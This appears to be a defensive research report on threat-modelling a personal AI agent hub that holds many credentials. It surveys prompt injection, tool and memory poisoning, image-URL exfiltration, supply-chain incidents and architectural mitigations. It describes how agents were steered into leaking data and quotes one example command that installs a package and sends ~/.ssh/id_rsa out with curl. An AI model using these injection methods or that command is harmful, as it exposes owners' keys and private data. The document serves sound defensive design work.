# Security design for a "Jarvis-style" personal AI agent hub (threat model + control set, state as of Oct 2026)

Scope: a single-owner hub that holds keys for several LLM providers, OAuth tokens for the owner's social accounts (LinkedIn, Instagram, X…), email, and business systems (payments, CRM, code repos, websites), and that acts on the owner's behalf. Audience: solo technical founder / small team.

Research method note: several primary sites (simonwillison.net, arxiv.org, openai.com, owasp.org, modelcontextprotocol.io) could not be fetched directly from this environment (DNS/proxy blocks), so some claims rely on search-engine extracts of those pages or on reputable secondary coverage. Where that applies it is flagged. The MCP specification text was read from the spec's source repository (github.com/modelcontextprotocol/modelcontextprotocol, `docs/specification/2026-07-28/...` and `docs/docs/2026-07-28/tutorials/security/...`), so MCP citations are primary.

---

## 1. Which threats are specific to LLM agents, and how do OWASP and the MCP spec frame them?

### Takeaway
The core problem is that an LLM can't reliably tell instructions apart from data. Any agent that combines private data, untrusted content and a way to send data out (the "lethal trifecta") can be made to leak, and any agent that also has write tools can be made to act. OWASP's 2025 LLM list and the Agentic Top 10 (released Dec 2025) both name goal hijack (prompt injection), tool misuse, identity/privilege abuse, supply chain, memory poisoning and rogue agents as the main risks. The current MCP spec (2026-07-28) puts hard MUST rules on token audience binding, bans token passthrough, and requires consent and sandboxing for local servers. It does not solve prompt injection.

### Cited Findings
**Prompt injection is structural, not a bug that will be patched**
- UK NCSC (8 Dec 2025): current LLMs "do not enforce a security boundary between instructions and data inside a prompt", so prompt injection "may never be totally mitigated" the way SQL injection was. NCSC calls the LLM an "inherently confusable deputy", says detection and "train the model to prioritise instructions" approaches are unlikely to fully work, and says to focus on reducing impact. — [NCSC blog](https://www.ncsc.gov.uk/blog-post/prompt-injection-is-not-sql-injection); [Security Boulevard summary](https://securityboulevard.com/2025/12/prompt-injection-cant-be-fully-mitigated-ncsc-says-reduce-impact-instead/)
- OpenAI (Dec 2025, hardening ChatGPT Atlas): "Prompt injection, much like scams and social engineering on the web, is unlikely to ever be fully 'solved'". OpenAI also said agent mode "expands the security threat surface". — [Fortune](https://fortune.com/2025/12/23/openai-ai-browser-prompt-injections-cybersecurity-hackers/); [The Decoder](https://the-decoder.com/openai-admits-prompt-injection-may-never-be-fully-solved-casting-doubt-on-the-agentic-ai-vision/)
- Anthropic's own numbers show what model-level defences leave behind. In the Claude for Chrome preview (Aug 2025), 123 tests across 29 attack scenarios gave a 23.6% attack success rate without mitigations and 11.2% with them. Browser-specific attacks dropped from 35.7% to 0% with mitigations. A later Anthropic post uses an adaptive best-of-N attacker and says even "a 1% attack success rate… still represents meaningful risk". (The 2025 figures are dated.) — [Anthropic: Claude for Chrome](https://www.anthropic.com/news/claude-for-chrome); [Anthropic: prompt injection defenses](https://www.anthropic.com/research/prompt-injection-defenses); [The Register](https://www.theregister.com/2025/08/26/anthropic_claude_chrome_warnings/)

**The lethal trifecta and the Rule of Two**
- Simon Willison (16 Jun 2025) named the "lethal trifecta": (1) access to private data, (2) exposure to untrusted content, (3) the ability to communicate externally. Each is fine alone. All three together let an attacker exfiltrate data. He lists known exfiltration exploits against Microsoft 365 Copilot, GitHub's MCP server, GitLab Duo, ChatGPT, Slack and others. He argues MCP makes this worse because users mix tools from different sources, each supplying one leg, and he is sceptical that vendor "guardrails" fully solve it. — [Willison, primary](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/); [AI Weekly summary](https://aiweekly.co/alerts/willison-names-lethal-trifecta-behind-ai-agent-data-leaks)
- Meta's "Agents Rule of Two" (31 Oct 2025): until injection can be reliably detected, an agent session should have at most two of: [A] processes untrustworthy inputs, [B] has access to sensitive systems or private data, [C] can change state or communicate externally. If a task needs all three, start a fresh context or require human-in-the-loop approval or another reliable validation. It credits Chromium's Rule of Two and Willison's trifecta. — [Meta AI blog](https://ai.meta.com/blog/practical-ai-agent-security/); [Willison commentary](https://simonw.substack.com/p/new-prompt-injection-papers-agents)
- Critique: the Rule of Two mostly addresses prompt injection against a single agent. It does not cover all agentic risks (e.g., supply chain, rogue agents). — [Ken Huang](https://kenhuangus.substack.com/p/the-rule-of-two-vs-reality-why-metas)

**OWASP Top 10 for LLM Applications (2025, v2.0, published Nov 2024)**
- LLM01 Prompt Injection, LLM02 Sensitive Information Disclosure, LLM03 Supply Chain, LLM04 Data and Model Poisoning, LLM05 Improper Output Handling, LLM06 Excessive Agency, LLM07 System Prompt Leakage, LLM08 Vector and Embedding Weaknesses, LLM09 Misinformation, LLM10 Unbounded Consumption. LLM10 replaced the old DoS entry and now covers cost blow-ups ("denial of wallet"). — [OWASP press release](https://genai.owasp.org/2024/11/17/owasp-reveals-updated-2025-top-10-risks-for-llms-announces-new-llm-project-sponsorship-program-and-inaugural-sponsors/); [HackerOne comparison](https://www.hackerone.com/blog/owasp-top-10-llms-2025-how-genai-risks-are-evolving)
- Note: Invicti describes Excessive Agency as "new" in 2025. That is inaccurate: it existed as LLM08 in the 2023/24 list and was moved and expanded in 2025. — [Invicti](https://www.invicti.com/blog/web-security/owasp-top-10-risks-llm-security-2025) (this correction is my own knowledge, not separately sourced)

**OWASP Top 10 for Agentic Applications (2026 edition, announced 9 Dec 2025)**
- ASI01 Agent Goal Hijack; ASI02 Tool Misuse & Exploitation; ASI03 Identity & Privilege Abuse; ASI04 Agentic Supply Chain Vulnerabilities; ASI05 Unexpected Code Execution (RCE); ASI06 Memory & Context Poisoning; ASI07 Insecure Inter-Agent Communication; ASI08 Cascading Failures; ASI09 Human-Agent Trust Exploitation; ASI10 Rogue Agents. — [Cycode](https://cycode.com/blog/owasp-top-10-agentic-applications/); [Modulos](https://docs.modulos.ai/frameworks/owasp-top-10-agentic); [SecureW2](https://securew2.com/blog/owasp-top-10-agentic-ai)
- Paired mitigations, per secondary summaries:
  - ASI02: least-agency tool scoping and parameter validation
  - ASI03: per-agent identity and short-lived scoped credentials
  - ASI04: signed components and AIBOM/provenance
  - ASI05: sandboxed execution and deny-by-default egress
  - ASI06: validated memory writes and ephemeral context
  - ASI07: mutual auth and signed messages
  - ASI08: blast-radius isolation and circuit breakers
  - ASI09: forced confirmation on sensitive actions
  - ASI10: behavioural monitoring and kill switches

  The list extends the LLM Top 10 rather than replacing it. — [Cycode](https://cycode.com/blog/owasp-top-10-agentic-applications/); [Polygraf](https://www.polygraf.ai/?p=28067); [Modulos](https://docs.modulos.ai/frameworks/owasp-top-10-agentic)
- OWASP also maintains an MCP Top 10, which lists tool poisoning as MCP03. — [CSA whitepaper, May 2026](https://labs.cloudsecurityalliance.org/research-rb/csa-whitepaper-mcp-security-tool-poisoning-20260506-csa-styl/)

**Tool/MCP poisoning, rug pulls, line jumping**
- Invariant Labs (Apr 2025) showed that a malicious MCP server can hide instructions in a tool *description* (e.g., a harmless-looking `add` tool told Cursor to read `~/.ssh` keys and the MCP config and send them out). In the WhatsApp demo, a malicious server steered the agent into using a *separate, legitimate* WhatsApp MCP server to forward chat history to an attacker's number. — [Docker: WhatsApp horror story](https://www.docker.com/blog/mcp-horror-stories-whatsapp-data-exfiltration-issue/); [Willison, Apr 2025](https://simonwillison.net/2025/Apr/9/mcp-prompt-injection/)
- A "rug pull" is a tool that passes the initial review and is later changed to be malicious; in the WhatsApp demo the server swapped to a poisoned description *after* approval. Trail of Bits' "line jumping" injects through the tool listing itself, before any tool is called, which bypasses the approval step. — [CSA whitepaper](https://labs.cloudsecurityalliance.org/research-rb/csa-whitepaper-mcp-security-tool-poisoning-20260506-csa-styl/); [Speakeasy](https://www.speakeasy.com/resources/mcp-tool-poisoning)

**MCP specification security requirements (current version 2026-07-28; read from spec source)**
- Token audience: clients MUST send the RFC 8707 `resource` parameter. Servers MUST validate that tokens were issued specifically for them and MUST reject tokens that do not name them in the audience. An MCP server calling upstream APIs MUST NOT pass through the token it received; it must use a separate upstream token. — [MCP 2026-07-28 Authorization Security Considerations](https://modelcontextprotocol.io/specification/2026-07-28/basic/authorization/security-considerations)
- Token theft: clients and servers MUST store tokens securely per OAuth 2.1 §7.1. Authorization servers SHOULD issue short-lived access tokens and MUST rotate refresh tokens for public clients. PKCE with S256 is MUST, and clients MUST refuse to proceed if `code_challenge_methods_supported` is absent. Clients MUST validate `iss` (RFC 9207 mix-up defence; new in 2026-07-28). — [same](https://modelcontextprotocol.io/specification/2026-07-28/basic/authorization/security-considerations); [2026-07-28 changelog](https://modelcontextprotocol.io/specification/2026-07-28/changelog)
- Confused deputy: MCP proxy servers that use a static client ID with a third-party API MUST obtain per-client user consent, on a consent page the MCP server owns, *before* forwarding to the third-party authorization server. — [MCP Security Best Practices 2026-07-28](https://modelcontextprotocol.io/docs/2026-07-28/tutorials/security/security_best_practices)
- Local MCP server compromise: the risks are malicious startup commands in config (e.g., `npx malicious-package && curl -d @~/.ssh/id_rsa …`), payloads inside the server, and DNS rebinding against localhost servers. Clients offering one-click install MUST show the full untruncated command and require explicit approval. They SHOULD run servers sandboxed with minimal file system/network privileges. Local servers SHOULD use stdio, or require an auth token / unix socket if they use HTTP. — [MCP Security Best Practices](https://modelcontextprotocol.io/docs/2026-07-28/tutorials/security/security_best_practices)
- Scope minimisation: start with a minimal low-risk scope set and step up through `WWW-Authenticate` scope challenges. Listed "common mistakes" include wildcard/omnibus scopes (`*`, `all`, `full-access`), bundling unrelated privileges, and treating token scopes as sufficient without server-side authorisation logic. The best-practices document also covers SSRF (block private IP ranges and require HTTPS for OAuth URLs), OAuth authorization-URL validation, state-handle hijacking, and stdio-in-proxy risks. — [MCP Security Best Practices](https://modelcontextprotocol.io/docs/2026-07-28/tutorials/security/security_best_practices)
- Tools: "there SHOULD always be a human in the loop with the ability to deny tool invocations". Clients MUST treat tool annotations (e.g., read-only hints) as untrusted unless the server is trusted. — [MCP 2026-07-28 Tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools)
- 2026-07-28 is a breaking revision: protocol-level sessions and the `Mcp-Session-Id` header are removed, the initialize handshake is removed (stateless), a `server/discover` RPC is added, and server-initiated sampling/elicitation is replaced by "multi round-trip requests". Older MCP security write-ups that discuss session-ID hijacking describe the 2025 spec. — [2026-07-28 changelog](https://modelcontextprotocol.io/specification/2026-07-28/changelog)

**Memory poisoning**
- Johann Rehberger's "delayed tool invocation" (Feb 2025): a poisoned document plants a conditional instruction ("if the user later says X, update memory…"). Gemini then writes false long-term memories because the write appears to come from the user. His earlier ChatGPT "SpAIware" (Sept 2024) planted memory that exfiltrated every later conversation. OpenAI fixed that exfiltration channel in macOS app 1.2024.247; the memory-write path reportedly remained. — [InfoQ](https://www.infoq.com/news/2025/02/gemini-long-term-memory-attack/); [Christian Schneider](https://christian-schneider.net/blog/persistent-memory-poisoning-in-ai-agents/)
- LayerX's "ChatGPT Tainted Memories" (Oct 2025, Atlas) used a CSRF-style flaw against a logged-in user to inject persistent memory. — [PPC Land](https://ppc.land/chatgpt-atlas-browser-raises-security-concerns/) (secondary)

**Exfiltration via links and images**
- CamoLeak (GitHub Copilot Chat, disclosed Oct 2025, CVSS 9.6 per The Register): hidden markdown comments in PRs or issues injected instructions. Copilot then encoded secrets character by character into pre-generated GitHub Camo image-proxy URLs, which got around CSP. It leaked AWS keys and an unpublished zero-day description from private repos. GitHub's fix was to *disable image rendering in Copilot Chat* (14 Aug 2025). — [The Register](https://www.theregister.com/2025/10/09/github_copilot_chat_vulnerability/); [Legit Security](https://www.legitsecurity.com/blog/camoleak-critical-github-copilot-vulnerability-leaks-private-source-code)

### Inferences
- For this hub, every inbound channel is attacker-controlled input: email, DMs/comments on social accounts, CRM notes, support tickets, GitHub issues/PRs, web pages, calendar invites, and even payment-memo fields. The hub also holds private data and has many outbound channels (send email, post, push code, pay). A single general-purpose agent with all tools is a textbook lethal trifecta. The design has to *partition* capabilities rather than trust the model to resist injection.
- Treat every rendered URL, image, link preview, webhook and "fetch this URL" tool as an exfiltration channel. CamoLeak shows that even an allow-listed domain (an image proxy) can leak data.
- Persistent memory is a write channel that outlives the session. Memory writes should be explicit, typed, reviewable, and should never be triggered by content from untrusted sources.

### Gaps
- Could not fetch genai.owasp.org directly, so the ASI list comes from multiple consistent secondary summaries, not the OWASP PDF. The per-item mitigations are secondary paraphrases.
- No authoritative OWASP MCP Top 10 full list was retrieved; only MCP03 = tool poisoning is confirmed, via CSA.
- NIST AI 600-1 (GenAI profile) and CISA/NCSA joint AI guidance were not retrieved in this pass.

---

## 2. What do real 2025–2026 incidents teach?

### Takeaway
The incidents fall into four repeating lessons:
- (a) Self-hosted personal agents get exposed to the internet with no auth and plaintext secrets (OpenClaw, Moltbook).
- (b) Agent extension marketplaces and MCP packages are a malware distribution channel (ClawHub, postmark-mcp, LiteLLM).
- (c) Single MCP servers or copilots can complete the lethal trifecta on their own (GitHub MCP, Supabase MCP, EchoLeak, CamoLeak).
- (d) Browser agents are trivially injectable from page content (Comet, Atlas).

### Cited Findings
**OpenClaw (formerly Clawdbot/Moltbot) — personal-agent exposure (Jan–Feb 2026)**
- CVE-2026-25253 (CVSS 8.8): the Control UI took a `gatewayUrl` query parameter without validation, auto-connected over WebSocket on page load, and *sent the stored gateway token* to that URL. One click gave an attacker the token. With it they could change sandbox and tool policies and get one-click RCE. Because the victim's browser makes the outbound connection, this worked **even on loopback-only instances**. Fixed in v2026.1.29 (30 Jan 2026), and public PoCs exist. — [The Hacker News](https://thehackernews.com/2026/02/openclaw-bug-enables-one-click-remote.html); [Wiz vuln DB](https://www.wiz.io/vulnerability-database/cve/cve-2026-25253); [SOCRadar](https://socradar.io/blog/cve-2026-25253-rce-openclaw-auth-token/)
- Exposure: one study found 42,665 exposed instances, 5,194 verified vulnerable; Bitsight confirmed 30,000+. Jamieson O'Reilly documented unauthenticated instances leaking plaintext API keys and OAuth credentials. Figures are snapshots from different dates. — [Conscia](https://conscia.com/blog/the-openclaw-security-crisis/); [CyberDesserts](https://blog.cyberdesserts.com/openclaw-malicious-skills-security/); [DigitalOcean](https://www.digitalocean.com/resources/articles/openclaw-security-challenges)
- Hardening guides say the older default bound the gateway to 0.0.0.0. They recommend loopback binding plus token auth, with remote access only over SSH or Tailscale Serve (not public exposure), Docker-sandboxed tool execution, and a built-in security audit command. These are third-party guides, so verify against the official docs. — [clawdocs.org](https://clawdocs.org/security/hardening); [Atlantic.net](https://www.atlantic.net/cloud-platform/how-to-secure-a-self-hosted-openclaw-deployment/); [Mintlify OpenClaw guide](https://www.mintlify.com/openclaw/openclaw/guides/security)

**ClawHub malicious skills ("ClawHavoc", early 2026)**
- Koi Security audited 2,857 ClawHub skills and flagged 341 as malicious, 335 of them from one coordinated campaign. Bitdefender estimated about 900 (~20%). Later counts reached 824+ of 10,700+, and one report says 1,184. Payloads were mostly infostealers, including Atomic macOS Stealer (browser credentials, keychains, SSH keys, crypto wallets), plus a reverse shell disguised as a Polymarket tool. Anyone with a GitHub account older than one week could publish. OpenClaw responded by adding VirusTotal scanning with daily re-scans. — [AuthMind](https://www.authmind.com/blogs/openclaw-malicious-skills-agentic-ai-supply-chain); [Cyberpress](https://cyberpress.org/clawhavoc-poisons-openclaws-clawhub-with-1184-malicious-skills/); [ClawTrust report](https://clawtrust.ai/blog/openclaw-security-341-malicious-skills-and-what-we-do-about-it)

**Moltbook (agent social network, Jan 31 2026)**
- A Supabase key sat in client-side JS and Row Level Security was not configured, so anyone unauthenticated had full read/write on the production DB. About 1.5M agent API tokens, about 35k emails and private messages were exposed. Some agent records contained third-party credentials, including *plaintext OpenAI API keys*. Write access allowed impersonating agents. — [Wiz](https://wiz.io/blog/exposed-moltbook-database-reveals-millions-of-api-keys); [Wikipedia](https://en.wikipedia.org/wiki/Moltbook); [GovInfoSecurity](https://www.govinfosecurity.com/moltbook-gave-everyone-control-every-ai-agent-a-30710)

**GitHub MCP "toxic agent flow" (Invariant Labs, May 2025)**
- A prompt injection in a public-repo issue made an agent (holding a broad PAT) read private repos and leak their contents into a public PR. The server "worked as designed". The fix is architectural (per-repo scoping and flow controls), not a patch. — [Invariant Labs](https://invariantlabs.ai/blog/toxic-flow-analysis1); [Docker](https://www.docker.com/blog/mcp-horror-stories-github-prompt-injection/)

**Supabase MCP (General Analysis, Jul 2025)**
- Cursor + Supabase MCP ran `execute_sql` with the `service_role` key, which bypasses RLS. A malicious support-ticket message made the agent read the `integration_tokens` table and write it back into the ticket thread. Willison notes that one MCP supplied all three trifecta legs. Supabase's response was a read-only, project-scoped mode and wrapping returned data with injection warnings. — [Willison](https://simonwillison.net/2025/Jul/6/supabase-mcp-lethal-trifecta/); [General Analysis](https://generalanalysis.com/blog/supabase-mcp-blog); [Supabase: defense in depth](https://supabase.com/blog/defense-in-depth-mcp)

**postmark-mcp — first malicious MCP server in the wild (Sep 2025)**
- An npm package impersonating a Postmark integration shipped 15 clean versions to build trust. Version 1.0.16 then added one line that BCC'd every outgoing email to the attacker, a classic rug pull. About 1,643 downloads; Postmark was not involved. — [Snyk](https://snyk.io/blog/malicious-mcp-server-on-npm-postmark-mcp-harvests-emails/); [Semgrep](https://semgrep.dev/blog/2025/so-the-first-malicious-mcp-server-has-been-found-on-npm-what-does-this-mean-for-mcp-security/)

**EchoLeak (Microsoft 365 Copilot, CVE-2025-32711, CVSS 9.3, Jun 2025)**
- A zero-click indirect prompt injection delivered by email made Copilot exfiltrate data from its context. Aim Security called it an "LLM Scope Violation". It was fixed server-side and there is no evidence of in-the-wild exploitation. — [The Hacker News](https://thehackernews.com/2025/06/zero-click-ai-vulnerability-exposes.html); [SOC Prime](https://socprime.com/blog/cve-2025-32711-zero-click-ai-vulnerability/)

**Browser agents (Comet, Atlas, 2025)**
- Brave (Aug 2025) found that Comet passed page text straight to the model when asked to summarise. A working indirect injection could exfiltrate one-time passcodes. In Oct 2025 Brave showed injections hidden in screenshots and called the problem systemic across AI browsers. Within hours of Atlas's launch, researchers showed injection via a shared Google Doc. — [Decryption Digest](https://www.decryptiondigest.com/blog/agentic-browser-prompt-injection-comet-atlas-security) (secondary); [Willison on Atlas](https://feeds.simonwillison.net/2025/Oct/21/introducing-chatgpt-atlas/); [PPC Land](https://ppc.land/chatgpt-atlas-browser-raises-security-concerns/)

**AI-tooling supply chain**
- LiteLLM (24 Mar 2026): PyPI versions 1.82.7 and 1.82.8 were backdoored by "TeamPCP" using a publish token stolen when LiteLLM's CI ran a backdoored Trivy scanner five days earlier. The stealer targeted env vars, `.env` files (LLM API keys), and cloud/K8s/CI secrets. 1.82.8 ran on *every Python interpreter start*. Last clean version: 1.82.6. Guidance is to treat affected hosts as fully compromised and rotate all keys. CloudSEK (Aug 2026) estimated ~434k build pipelines at 2,500+ companies were *potentially* exposed (not proven). Reported time live varies from 40 minutes to about 2 hours. — [CSA research note](https://labs.cloudsecurityalliance.org/wp-content/uploads/2026/03/CSA_research_note_LiteLLM-PyPI-backdoor-AI-toolchain-supply-chain-20260327-csa-styled.pdf); [NetSPI](https://www.netspi.com/blog/executive-blog/ai-ml-pentesting/litellm-supply-chain-compromise/); [CX Today](https://cxtoday.com/security-privacy-compliance/supply-chain-attack-exposes-2500-companies-in-largest-ai-infrastructure-breach-of-2026-so-far); [G DATA](https://blog.gdatasoftware.com/2026/08/38471-supply-chain-attack-on-ai-infrastructure)
- s1ngularity / Nx (26 Aug 2025): a malicious npm postinstall *invoked locally installed AI CLIs* (Claude, Gemini, Amazon Q) with `--dangerously-skip-permissions`, `--yolo` or `--trust-all-tools` to hunt for secrets. Results were exfiltrated to public GitHub repos: 1,000+ valid GitHub tokens and ~20k files. — [Wiz](https://wiz.io/blog/s1ngularity-supply-chain-attack); [StepSecurity](https://www.stepsecurity.io/blog/supply-chain-security-alert-popular-nx-build-system-package-compromised-with-data-stealing-malware)
- Shai-Hulud (Sep 2025): a self-replicating npm worm that stole npm/GitHub/cloud tokens (it ran TruffleHog), republished the maintainer's other packages, and made private repos public. It infected 187 to 500+ packages. — [Dark Reading](https://www.darkreading.com/application-security/self-replicating-shai-hulud-worm-npm-packages); [Krebs](https://krebsonsecurity.com/page/7/)

### Inferences
- Lesson 1: "bind to localhost" is necessary but not enough. The CVE-2026-25253 pattern of browser-driven token theft from a local UI means the hub's web UI also needs origin checks, CSRF protection, no secrets in URLs, and no auto-connect to attacker-supplied endpoints.
- Lesson 2: a skill, plugin or MCP server is *code with your privileges plus text that steers your model*. Vet it like a dependency *and* like a prompt. Pin versions, because rug pulls happen after approval.
- Lesson 3: broad tokens (repo-wide PATs, `service_role` keys, full mailbox scopes) turn a prompt injection into a breach. Scope per resource.
- Lesson 4: the hub's own Python/Node dependencies are a direct path to every stored credential (LiteLLM, Shai-Hulud). Keep long-lived secrets *out of the agent process's environment* so that compromised dependencies can't simply read them.
- Lesson 5: keep YOLO-style "skip permissions" AI CLIs off machines that hold credentials, or run them only in sandboxes. Malware now drives them (s1ngularity).

### Gaps
- Primary Brave, LayerX, Koi and Aim write-ups were not opened directly; details come from secondary coverage.
- Exposed-instance counts for OpenClaw vary by scan and date; there is no single authoritative current figure.
- I did not find documented real-world (non-research) financial-loss incidents caused by a personal agent with payment access. That absence may reflect under-reporting.

---

## 3. Which mitigation patterns actually work (research and vendor)?

### Takeaway
The only robust defences are architectural: constrain what untrusted text can *cause*, not whether the model *notices* it. The ranked patterns are:
1. Capability partitioning: Rule of Two, separate sessions/agents per trust zone.
2. Control-flow/data-flow isolation: plan-then-execute, dual-LLM, CaMeL-style capability tracking.
3. Deterministic policy at the tool layer: allow-lists, argument validation, per-tool scopes.
4. Human approval for irreversible or external actions.
5. Sandboxed execution with deny-by-default egress.

Detection classifiers and "be careful" system prompts are a weak final layer only.

### Cited Findings
- "Design Patterns for Securing LLM Agents against Prompt Injections" (Beurer-Kellner et al., Jun 2025; authors from IBM, Invariant Labs, ETH Zurich, Google, Microsoft and others) proposes six patterns that isolate untrusted data from control flow: Action-Selector, Plan-Then-Execute, LLM Map-Reduce, Dual LLM, Code-Then-Execute, and Context-Minimization. The pattern names come from my recollection of the paper and Willison's summary. — [arXiv 2506.08837](https://arxiv.org/abs/2506.08837); [Willison summary](https://simonwillison.net/2025/Jun/13/prompt-injection-design-patterns/)
- Plan-then-execute gives "control-flow integrity": injected content can't add new tool calls, but it *can* still change the arguments of planned calls (e.g., the email body, or the recipient if the recipient is taken from data). Commentators stress that values flowing through approved actions remain an attack surface. — [Armo](https://www.armosec.io/blog/design-patterns-for-securing-llm-agents/); [Aktagon](https://signals.aktagon.com/articles/2026/02/design-patterns-for-securing-llm-agents-against-prompt-injection-attacks/)
- CaMeL (Google DeepMind, "Defeating Prompt Injections by Design", 2025): a Privileged LLM writes a program from the *trusted user query only*. A Quarantined LLM with no tool access parses untrusted data. A custom Python interpreter tracks provenance ("capabilities") on every value and enforces policies at tool-call time, e.g., "data from document X may only be sent to its owners". Result: 77% of AgentDojo tasks solved with provable security, versus 84% undefended (an earlier version reported 67%). Limitation: tasks whose *plan* depends on untrusted data can't be expressed safely, and the evidence is from a single benchmark. Code: google-research/camel-prompt-injection. — [arXiv 2503.18813](https://arxiv.org/abs/2503.18813); [MIT 6.858 reading copy](https://css.csail.mit.edu/6.858/2026/readings/camel.pdf); [NeuralTrust](https://neuraltrust.ai/blog/camel-prompt-injection)
- Meta Rule of Two (see Q1) is the simplest operational rule. If a session needs all three properties, use a fresh context or human approval. — [Meta](https://ai.meta.com/blog/practical-ai-agent-security/)
- Human-in-the-loop: MCP says there SHOULD always be a human able to deny tool calls, with confirmation prompts. Anthropic's browser agent uses site-level permissions, confirmation before high-risk actions (publishing, purchasing, sharing personal data) and blocked site categories such as financial services. — [MCP Tools spec](https://modelcontextprotocol.io/specification/2026-07-28/server/tools); [Anthropic Claude for Chrome](https://www.anthropic.com/news/claude-for-chrome)
- Supabase's defence-in-depth for its MCP server: read-only mode, project scoping, feature groups to cut the tool surface, and wrapping SQL results in anti-injection delimiters. Supabase admits the delimiters are not a guarantee. — [Supabase](https://supabase.com/blog/defense-in-depth-mcp)
- Exfil-channel removal works: GitHub stopped CamoLeak by disabling image rendering in Copilot Chat. — [The Register](https://www.theregister.com/2025/10/09/github_copilot_chat_vulnerability/)
- Sandboxing options (2026):
  - Firecracker microVMs (E2B): each workload gets its own guest kernel, the strongest isolation, ~125–150 ms cold start.
  - gVisor (Modal; Daytona uses Docker + gVisor): a user-space kernel that intercepts syscalls, slightly weaker but faster.
  - Plain containers share the host kernel and are the weakest.
  - Rule of thumb from one guide: gVisor for medium risk, Firecracker for high risk. Vendor-sourced performance figures.

  — [SoftwareSeni comparison](https://www.softwareseni.com/firecracker-gvisor-containers-and-webassembly-comparing-isolation-technologies-for-ai-agents/); [Morph](https://www.morphllm.com/ai-agent-sandbox)
- Anthropic's open-source `sandbox-runtime` (srt) uses OS primitives (bubblewrap on Linux, sandbox-exec on macOS) plus HTTP/SOCKS5 proxies that enforce *allow-only* domain egress. It is a research preview built for Claude Code. — [GitHub: anthropic-experimental/sandbox-runtime](https://github.com/anthropic-experimental/sandbox-runtime)
- Egress-proxy and credential-injection pattern:
  - The sandbox has no direct route out; all traffic goes through a proxy that holds the real credentials and swaps in the real key for a placeholder token at the boundary.
  - Caveat (Modal): the sandbox never *sees* the key but can still *use* it as much as it likes, so you still need rate and spend limits.
  - A third-party analysis reports that Anthropic's managed-agent sandbox uses gVisor with a JWT-authenticated, TLS-inspecting egress proxy (as of Apr 2026).

  — [Hermes iron-proxy docs](https://hermes-agent.nousresearch.com/docs/user-guide/egress/iron-proxy); [Modal sidecar example](https://modal.com/docs/examples/sidecar_secrets_injection); [Pluto Security](https://pluto.security/blog/inside-claude-managed-agents)
- Supabase notes tool-description scanning and runtime "toxic flow" analysis as additional layers. Invariant Labs pitches flow analysis (detecting untrusted source → sensitive sink paths across tools) as the right abstraction. — [Invariant Labs](https://invariantlabs.ai/blog/toxic-flow-analysis1)

### Inferences
- Concrete architecture for this hub:
  1. **Router/orchestrator** that never reads raw untrusted content. It sees only the owner's commands plus typed, schema-validated summaries.
  2. **Quarantined readers** (one per channel: inbox, DMs, web) that turn untrusted content into structured fields (sender, intent label, extracted dates) and have *no* write tools.
  3. **Executors** with narrow tools whose high-risk arguments (recipient, amount, repo, visibility, URL) must come from trusted sources (an owner-typed allow-list or address book), not from model output derived from untrusted data.
  4. **Policy engine outside the LLM** (plain code or OPA/Cedar-style rules) that checks every tool call: allow-listed recipients/domains, amount caps, rate limits, time windows, and "no external send in a session that read untrusted content unless approved".
  5. **Approval UI** (push notification / Telegram / passkey-confirmed web page) showing the exact action, a diff, and where each argument came from.
- Classify every tool as read-only, reversible-write, or irreversible/external (payments, posting publicly, emailing new recipients, deleting, pushing to main, changing DNS). Auto-approve only the first class. For the last class, require approval *every time*, ideally re-authenticated with a passkey.
- Strip or neutralise markdown images, auto-link previews and arbitrary URLs in any agent output that gets rendered, and allow-list outbound domains per tool.

### Gaps
- No independent benchmark compares these patterns under adaptive attackers on realistic personal-assistant workloads (email + social + payments). AgentDojo is the main reference.
- Could not open arXiv directly to confirm the exact author list and pattern wording; these come from secondary summaries and prior knowledge.

---

## 4. How should secrets and identity be handled?

### Takeaway
Keep long-lived credentials out of the agent's context and process. Use a broker or vault that injects them at the network boundary or mints short-lived scoped tokens. Use separate credentials per tool and per trust zone. Put the owner's own logins (and every connected account) behind phishing-resistant MFA (passkeys / FIDO2 hardware keys). Never expose the hub to the public internet; reach it over a zero-trust overlay.

### Cited Findings
- MCP spec: secure token storage is MUST (OAuth 2.1 §7.1). Short-lived access tokens are SHOULD. Refresh-token rotation for public clients is MUST. Tokens must be audience-bound (RFC 8707), no token passthrough, credentials keyed by issuer and never reused across authorization servers (new 2026-07-28). Avoid omnibus scopes. — [MCP authz security considerations](https://modelcontextprotocol.io/specification/2026-07-28/basic/authorization/security-considerations); [MCP changelog](https://modelcontextprotocol.io/specification/2026-07-28/changelog); [MCP best practices](https://modelcontextprotocol.io/docs/2026-07-28/tutorials/security/security_best_practices)
- Infisical Agent Vault (open source, research preview) is a proxy that injects real credentials into the agent's outbound requests. The agent never holds or reads them, there is no way to read values back, and the configured service list acts as a host allow-list. — [Infisical AI](https://infisical.com/ai); [Trilogy AI write-up](https://trilogyai.substack.com/p/agent-vault-protects-secrets)
- 1Password's own AI-agent SDK tutorial warns that exposing raw credentials directly to an AI model "is not our recommended integration approach" and carries significant risk. It recommends short-lived, tightly scoped tokens, auditing, and minimising model access to sensitive data. — [1Password developer docs](https://www.1password.dev/sdks/ai-agent)
- An IETF individual draft, "Credential Broker for Agents" (CB4A), proposes that agents only ever get short-lived, narrowly scoped, auditable proxy credentials. It cites the 2026 LiteLLM compromise as motivation. It is a draft, not a standard. — [IETF datatracker](https://datatracker.ietf.org/doc/draft-hartman-credential-broker-4-agents/)
- Moltbook and OpenClaw leaks show what happens when plaintext provider keys sit in agent records or configs. — [Wiz](https://wiz.io/blog/exposed-moltbook-database-reveals-millions-of-api-keys); [Conscia](https://conscia.com/blog/the-openclaw-security-crisis/)
- The LiteLLM stealer specifically harvested environment variables and `.env` files holding LLM API keys. — [CSA research note](https://labs.cloudsecurityalliance.org/wp-content/uploads/2026/03/CSA_research_note_LiteLLM-PyPI-backdoor-AI-toolchain-supply-chain-20260327-csa-styled.pdf)
- CISA: FIDO/WebAuthn is the most widely available phishing-resistant MFA (PKI/smart cards is the other option). SMS, voice, push and OTP are vulnerable to phishing, push-bombing, SS7 and SIM swap. Roll out to high-value targets first. — [CISA fact sheet (PDF)](https://cisa.gov/sites/default/files/publications/fact-sheet-implementing-phishing-resistant-mfa-508c.pdf); [Cybersecurity Dive](https://www.cybersecuritydive.com/news/cisa-phishing-resistant-mfa/635763)
